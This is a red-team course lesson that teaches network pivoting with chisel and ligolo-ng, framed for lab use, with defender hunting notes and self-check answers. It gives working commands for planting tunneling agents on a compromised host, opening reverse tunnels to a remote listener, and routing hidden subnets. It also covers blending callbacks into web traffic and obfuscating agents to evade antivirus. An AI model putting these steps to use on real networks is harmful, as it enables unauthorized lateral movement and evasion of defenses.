---
title: chisel and ligolo-ng
status: draft
level: intermediate
time: 75 min
created: 2026-12-20
prerequisites: [08-pivoting/02-ssh-tunneling-proxychains]
tools: [chisel, ligolo-ng, proxychains]
lab-safe: yes
---

# Lesson 08.03 — chisel and ligolo-ng

> After this lesson you can pivot through a Windows or SSH-less host using chisel (SOCKS over HTTP) and ligolo-ng (the modern tun-interface pivot), including double pivots.

## 1. Concept

When the pivot has no SSH (common on Windows), you upload a small tunneling binary:

- **chisel:** a single Go binary; runs a server on your box and a client on the pivot (or vice-versa), giving a SOCKS proxy or port forwards over HTTP/WebSocket — firewall-friendly.
- **ligolo-ng:** the modern favourite. The agent on the pivot connects back to your proxy, which creates a local `tun` interface. You just `ip route add` the hidden subnet to that interface and every tool works natively — no proxychains, no `-sT` limitation, and it handles UDP and double pivots cleanly.

Analogy: chisel is a portable pipe you carry in; ligolo-ng is a snap-on network adapter that makes the hidden subnet look like it's wired to your laptop.

New terms (→ `GLOSSARY.md`): **chisel reverse/forward**, **ligolo agent/proxy**, **tun interface**, **double pivot**.

## 2. Why it matters

- **Defender's view:** these produce a long-lived outbound connection from an internal host to an external listener on 80/443 — a key hunting signal.
- **Attacker's view:** works where SSH doesn't (Windows), carries full tool traffic, and ligolo's tun model removes proxychains friction — the current standard for OSCP/CRTO pivoting.

## 3. Essential commands

| Command | What it does |
|---------|--------------|
| `chisel server -p 8080 --reverse` | chisel server (your box) |
| `chisel client YOUR_IP:8080 R:socks` | chisel client (pivot) → reverse SOCKS on your :1080 |
| `chisel client YOUR_IP:8080 R:3389:10.10.20.6:3389` | chisel reverse port forward |
| `./proxy -selfcert -laddr 0.0.0.0:11601` | ligolo-ng proxy (your box) |
| `agent -connect YOUR_IP:11601 -ignore-cert` | ligolo-ng agent (pivot) |
| `session` → `start` ; `ip route add 10.10.20.0/24 dev ligolo` | route the subnet via ligolo |

## 4. Demonstration

**chisel reverse SOCKS** (pivot has no SSH). On your box:

```bash
chisel server -p 8080 --reverse
```

On the pivot (after uploading chisel):

```bash
./chisel client 192.168.56.1:8080 R:socks
```

Now `socks5 127.0.0.1 1080` is live — use proxychains as in Lesson 08.02:

```bash
proxychains -q crackmapexec smb 10.10.20.6
```

**ligolo-ng (no proxychains).** Your box:

```bash
sudo ip tuntap add user $USER mode tun ligolo && sudo ip link set ligolo up
./proxy -selfcert -laddr 0.0.0.0:11601
```

Pivot (upload the agent):

```bash
./agent -connect 192.168.56.1:11601 -ignore-cert
```

Back in the ligolo console:

```text
ligolo-ng » session        # pick the agent
[Agent] » start
# on your box, route the hidden subnet into the tunnel:
sudo ip route add 10.10.20.0/24 dev ligolo
```

```bash
nmap -sT 10.10.20.6        # works directly, no proxychains
```

**Double pivot:** repeat from the second compromised host — ligolo-ng's `listener`/multiple agents chain networks you reach only via the first pivot.

What to notice: chisel = SOCKS, still needs proxychains; ligolo = a real route, tools "just work." Serve the binary to the pivot via your http.server / SMB (Lesson 03.04). Use ports 80/443 for the callback to blend with egress rules.

## 5. Hands-on practice

Target: *your lab with an SSH-less (e.g. Windows) pivot.*

1. Upload chisel to the pivot; set up a reverse SOCKS; scan a hidden host via proxychains.
2. Tear it down; set up ligolo-ng (tun + proxy + agent).
3. Add the hidden subnet route; nmap/CME a host directly.
4. Reach an internal service end-to-end (e.g. SMB or RDP) through ligolo.
5. If your lab has a third network, attempt a double pivot.

## 6. Verification

- [ ] I pivoted with chisel reverse SOCKS.
- [ ] I pivoted with ligolo-ng's tun interface.
- [ ] I reached an internal service through the tunnel.
- [ ] I can explain chisel-vs-ligolo trade-offs.

## 7. Check yourself

1. When would you pick chisel/ligolo over SSH tunneling?
2. What does `R:socks` do in chisel?
3. Why does ligolo-ng not need proxychains?
4. What callback ports blend best and why?

(Answers at the bottom.)

## 8. Ethics and safety note

These upload attacker binaries and open persistent tunnels across segmentation — lab/authorized scope only. Remove the agent/chisel binary and routes when finished. See `01-docs/ETHICS-AND-LEGAL.md`.

## 9. Documentation

Save the exact server/agent commands, routes added, and what you reached to `12-labs/<box>/`. Commit:

```bash
git add -A && git commit -m "redteam: add pivoting 08.03 (chisel and ligolo)"
```

## Troubleshooting

| Problem | Likely cause | Fix |
|---------|--------------|-----|
| chisel client won't connect | Wrong IP/port or egress | Use 80/443; confirm server `--reverse` |
| ligolo route no traffic | tun not up / no `start` | Bring up `ligolo` iface; `start` the session; check `ip route` |
| Version mismatch | client/server differ | Match chisel versions; match ligolo proxy/agent |
| AV kills agent | Signatured binary | Rebuild/obfuscate; lab AV off |

## Further reading

- chisel README; ligolo-ng wiki (double pivot); HackTricks pivoting tools.

## Answers

1. When the pivot lacks SSH (typically Windows), or you want a cleaner tun-based route and UDP/double-pivot support.
2. It establishes a reverse SOCKS proxy from the pivot back to your chisel server (default on your `:1080`).
3. It creates a `tun` interface and you route the subnet through it, so the OS forwards traffic natively — no per-tool proxy.
4. 80 and 443: outbound web is almost always allowed, so the callback blends with normal traffic and egress filtering.
